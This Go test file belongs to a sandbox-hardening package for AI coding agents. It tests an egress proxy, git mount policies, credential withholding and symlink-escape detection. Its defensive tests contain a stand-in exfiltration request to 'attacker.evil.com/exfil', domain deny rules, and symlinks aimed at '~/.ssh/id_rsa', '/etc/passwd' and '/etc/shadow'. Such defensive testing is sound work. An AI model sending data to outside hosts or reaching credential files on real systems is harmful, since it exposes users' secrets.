package hardening

import (
	"bufio"
	"fmt"
	"github.com/dl4sec/hardshell/internal/agent"
	"github.com/dl4sec/hardshell/internal/config"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestEgressProxyAllowAndBlock(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("upstream-ok"))
	}))
	defer upstream.Close()

	upURL, err := url.Parse(upstream.URL)
	if err != nil {
		t.Fatalf("parse upstream url: %v", err)
	}

	eng := NewEngine()
	proxyURLStr, cleanup, err := eng.StartEgressProxy(NetworkAgentOnly, EgressPolicy{Allowed: []string{"127.0.0.1", "api.anthropic.com"}})
	if err != nil {
		t.Fatalf("StartEgressProxy: %v", err)
	}
	defer cleanup()

	// Replace GatewayPlaceholderHost with 127.0.0.1 for host-side testing
	localProxyURLStr := strings.ReplaceAll(proxyURLStr, GatewayPlaceholderHost, "127.0.0.1")
	proxyURL, err := url.Parse(localProxyURLStr)
	if err != nil {
		t.Fatalf("parse proxy url: %v", err)
	}

	client := &http.Client{
		Transport: &http.Transport{
			Proxy: http.ProxyURL(proxyURL),
		},
	}

	// 1. Plain HTTP to untrusted domain -> 403 + X-HardShell-Block-Reason
	resp, err := client.Get("http://attacker.evil.com/exfil")
	if err != nil {
		t.Fatalf("GET untrusted domain failed: %v", err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 Forbidden for untrusted HTTP domain, got %d", resp.StatusCode)
	}
	if got := resp.Header.Get(BlockReasonHeader); got != BlockReasonValue {
		t.Fatalf("expected %s=%q, got %q", BlockReasonHeader, BlockReasonValue, got)
	}

	// 2. HTTPS CONNECT tunnel to untrusted domain -> 403 + X-HardShell-Block-Reason before TLS
	conn, err := net.Dial("tcp", proxyURL.Host)
	if err != nil {
		t.Fatalf("dial proxy: %v", err)
	}
	defer conn.Close()

	_, _ = fmt.Fprintf(conn, "CONNECT attacker.evil.com:443 HTTP/1.1\r\nHost: attacker.evil.com:443\r\n\r\n")
	br := bufio.NewReader(conn)
	connectResp, err := http.ReadResponse(br, &http.Request{Method: http.MethodConnect})
	if err != nil {
		t.Fatalf("read CONNECT response: %v", err)
	}
	_ = connectResp.Body.Close()
	if connectResp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 Forbidden on CONNECT to untrusted domain, got %d", connectResp.StatusCode)
	}
	if got := connectResp.Header.Get(BlockReasonHeader); got != BlockReasonValue {
		t.Fatalf("expected CONNECT %s=%q, got %q", BlockReasonHeader, BlockReasonValue, got)
	}

	// 3. Allowed domain (127.0.0.1 test server) -> 200 OK
	okResp, err := client.Get(fmt.Sprintf("http://127.0.0.1:%s/test", upURL.Port()))
	if err != nil {
		t.Fatalf("GET allowed domain failed: %v", err)
	}
	_ = okResp.Body.Close()
	if okResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK for allowed domain, got %d", okResp.StatusCode)
	}
}

func TestEgressProxyBlocksConnectorProxy(t *testing.T) {
	eng := NewEngine()
	// Default allow/deny lists: "anthropic.com" is allowed by suffix, mcp-proxy is denied.
	proxyURLStr, cleanup, err := eng.StartEgressProxy(NetworkAgentOnly, claudeRules(t))
	if err != nil {
		t.Fatalf("StartEgressProxy: %v", err)
	}
	defer cleanup()
	proxyURL, err := url.Parse(strings.ReplaceAll(proxyURLStr, GatewayPlaceholderHost, "127.0.0.1"))
	if err != nil {
		t.Fatal(err)
	}

	// Plain HTTP: refused before any upstream dial.
	client := &http.Client{Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)}}
	resp, err := client.Get("http://mcp-proxy.anthropic.com/v1/mcp")
	if err != nil {
		t.Fatalf("GET via proxy: %v", err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden || resp.Header.Get(BlockReasonHeader) != BlockReasonPolicyValue {
		t.Fatalf("expected 403 %q, got %d %q", BlockReasonPolicyValue, resp.StatusCode, resp.Header.Get(BlockReasonHeader))
	}

	// CONNECT: refused before the tunnel is established.
	conn, err := net.Dial("tcp", proxyURL.Host)
	if err != nil {
		t.Fatalf("dial proxy: %v", err)
	}
	defer conn.Close()
	_, _ = fmt.Fprintf(conn, "CONNECT mcp-proxy.anthropic.com:443 HTTP/1.1\r\nHost: mcp-proxy.anthropic.com:443\r\n\r\n")
	connectResp, err := http.ReadResponse(bufio.NewReader(conn), &http.Request{Method: http.MethodConnect})
	if err != nil {
		t.Fatalf("read CONNECT response: %v", err)
	}
	_ = connectResp.Body.Close()
	if connectResp.StatusCode != http.StatusForbidden || connectResp.Header.Get(BlockReasonHeader) != BlockReasonPolicyValue {
		t.Fatalf("expected CONNECT 403 %q, got %d %q", BlockReasonPolicyValue, connectResp.StatusCode, connectResp.Header.Get(BlockReasonHeader))
	}
}

func TestEgressRulesCheck(t *testing.T) {
	rules := claudeRules(t)
	cases := map[string]string{
		"api.anthropic.com":         "",
		"claude.ai":                 "",
		"mcp-proxy.anthropic.com":   BlockReasonPolicyValue,
		"MCP-PROXY.anthropic.com.":  BlockReasonPolicyValue,
		"x.mcp-proxy.anthropic.com": BlockReasonPolicyValue,
		"attacker.evil.com":         BlockReasonValue,
	}
	for host, want := range cases {
		if got := rules.check(host); got != want {
			t.Errorf("check(%q) = %q, want %q", host, got, want)
		}
	}
}

func claudeRules(t *testing.T) EgressPolicy {
	t.Helper()
	r, err := agent.LoadDefaultRegistry()
	if err != nil {
		t.Fatal(err)
	}
	p, err := ResolveEgress(r, "claude", config.Domains{})
	if err != nil {
		t.Fatal(err)
	}
	return p
}

func TestExtractTLSSNI(t *testing.T) {
	// Minimal valid TLS 1.2 ClientHello record carrying SNI "api.anthropic.com"
	sniName := "api.anthropic.com"
	sniBytes := []byte(sniName)
	extData := []byte{
		0x00, byte(len(sniBytes) + 3), // server_name_list length
		0x00,                      // name_type = host_name (0)
		0x00, byte(len(sniBytes)), // host_name length
	}
	extData = append(extData, sniBytes...)

	extBlock := []byte{
		0x00, 0x00, // extension type = server_name (0)
		0x00, byte(len(extData)),
	}
	extBlock = append(extBlock, extData...)

	var hsBody []byte
	hsBody = append(hsBody, 0x03, 0x03)             // client_version TLS 1.2
	hsBody = append(hsBody, make([]byte, 32)...)    // random (32 bytes)
	hsBody = append(hsBody, 0x00)                   // session_id length = 0
	hsBody = append(hsBody, 0x00, 0x02, 0x13, 0x01) // cipher_suites (2 bytes)
	hsBody = append(hsBody, 0x01, 0x00)             // compression_methods (1 byte)
	hsBody = append(hsBody, 0x00, byte(len(extBlock)))
	hsBody = append(hsBody, extBlock...)

	hs := []byte{0x01, 0x00, 0x00, byte(len(hsBody))}
	hs = append(hs, hsBody...)

	record := []byte{0x16, 0x03, 0x01, 0x00, byte(len(hs))}
	record = append(record, hs...)

	got := extractTLSSNI(record)
	if got != sniName {
		t.Fatalf("extractTLSSNI got %q, want %q", got, sniName)
	}
}

func TestBuildMountsAndGitPolicies(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	if err := os.Mkdir(filepath.Join(home, ".ssh"), 0700); err != nil {
		t.Fatal(err)
	}
	workDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(workDir, ".git"), 0o755); err != nil {
		t.Fatalf("mkdir .git: %v", err)
	}

	eng := NewEngine()

	// read-only should include both /workspace (RW) and /workspace/.git (RO)
	roMounts, err := eng.BuildMounts(GitReadOnly, workDir, nil)
	if err != nil {
		t.Fatalf("BuildMounts(read-only): %v", err)
	}
	if len(roMounts) != 2 {
		t.Fatalf("expected 2 mounts for read-only git, got %d: %+v", len(roMounts), roMounts)
	}
	if roMounts[0].GuestPath != "/workspace" || roMounts[0].ReadOnly {
		t.Fatalf("unexpected workspace mount: %+v", roMounts[0])
	}
	if roMounts[1].GuestPath != "/workspace/.git" || !roMounts[1].ReadOnly {
		t.Fatalf("expected /workspace/.git read-only mount, got %+v", roMounts[1])
	}

	// local-only should only mount /workspace (RW) without the RO .git overlay
	localMounts, err := eng.BuildMounts(GitLocalOnly, workDir, nil)
	if err != nil {
		t.Fatalf("BuildMounts(local-only): %v", err)
	}
	if len(localMounts) != 1 {
		t.Fatalf("expected 1 mount for local-only git, got %d", len(localMounts))
	}
	if _, err := eng.BuildMounts(GitPolicy("unrestricted"), workDir, nil); err == nil {
		t.Fatal("accepted removed Git mode")
	}

	// Linked worktree / submodule with a .git file must be rejected in read-only mode
	worktreeDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(worktreeDir, ".git"), []byte("gitdir: ../.git/worktrees/wt\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := eng.BuildMounts(GitReadOnly, worktreeDir, nil); err == nil {
		t.Fatal("expected read-only Git policy to reject a .git file")
	}
	if _, err := eng.BuildMounts(GitLocalOnly, worktreeDir, nil); err != nil {
		t.Fatalf("expected local-only Git policy to allow a .git file: %v", err)
	}
}

func TestGuestBootSpecWithholdsHostGitCredentials(t *testing.T) {
	t.Setenv("GITHUB_TOKEN", "ambient")
	prepared := agent.PreparedAgent{Env: map[string]string{"GH_TOKEN": "token", "GITLAB_TOKEN": "token", "SSH_AUTH_SOCK": "socket", "GIT_ASKPASS": "helper", "AGENT_SETTING": "keep"}}
	for _, mode := range []GitPolicy{GitReadOnly, GitLocalOnly} {
		spec, err := NewEngine().BuildGuestBootSpec(prepared, mode, NetworkUnrestricted, "", nil)
		if err != nil {
			t.Fatal(err)
		}
		for _, k := range []string{"GITHUB_TOKEN", "GH_TOKEN", "GITLAB_TOKEN", "SSH_AUTH_SOCK", "GIT_ASKPASS"} {
			if _, ok := spec.Env[k]; ok {
				t.Errorf("%s: forwarded %s", mode, k)
			}
		}
		if spec.Env["AGENT_SETTING"] != "keep" || spec.Env["GIT_TERMINAL_PROMPT"] != "0" {
			t.Errorf("%s: unexpected guest environment", mode)
		}
	}
}

func TestVerifyWorkspaceSymlinks(t *testing.T) {
	workDir := t.TempDir()
	subDir := filepath.Join(workDir, "sub")
	if err := os.MkdirAll(subDir, 0o755); err != nil {
		t.Fatalf("mkdir sub: %v", err)
	}
	if err := os.WriteFile(filepath.Join(workDir, "README.md"), []byte("hi"), 0o644); err != nil {
		t.Fatalf("write README: %v", err)
	}

	// Safe internal symlink
	if err := os.Symlink("../README.md", filepath.Join(subDir, "safe_link")); err != nil {
		t.Fatalf("create safe symlink: %v", err)
	}
	// Escaping relative symlink
	if err := os.Symlink("../../../.ssh/id_rsa", filepath.Join(subDir, "escape_rel")); err != nil {
		t.Fatalf("create escaping relative symlink: %v", err)
	}
	// Escaping absolute symlink
	if err := os.Symlink("/etc/passwd", filepath.Join(workDir, "escape_abs")); err != nil {
		t.Fatalf("create escaping absolute symlink: %v", err)
	}

	eng := NewEngine()
	escapes, err := eng.VerifyWorkspaceSymlinks(workDir)
	if err != nil {
		t.Fatalf("VerifyWorkspaceSymlinks: %v", err)
	}

	if len(escapes) != 2 {
		t.Fatalf("expected 2 escaping symlinks, got %d: %v", len(escapes), escapes)
	}

	// Pre-existing unchanged symlinks are filtered out; new or modified targets are reported.
	before := append([]string(nil), escapes...)
	if err := os.Remove(filepath.Join(workDir, "escape_abs")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/etc/shadow", filepath.Join(workDir, "escape_abs")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/tmp/new_escape", filepath.Join(workDir, "new_escape")); err != nil {
		t.Fatal(err)
	}
	after, err := eng.VerifyWorkspaceSymlinks(workDir)
	if err != nil {
		t.Fatalf("VerifyWorkspaceSymlinks(after): %v", err)
	}
	diff := DiffSymlinks(before, after)
	if len(diff) != 2 {
		t.Fatalf("expected 2 new/modified escaping symlinks, got %d: %v", len(diff), diff)
	}
}
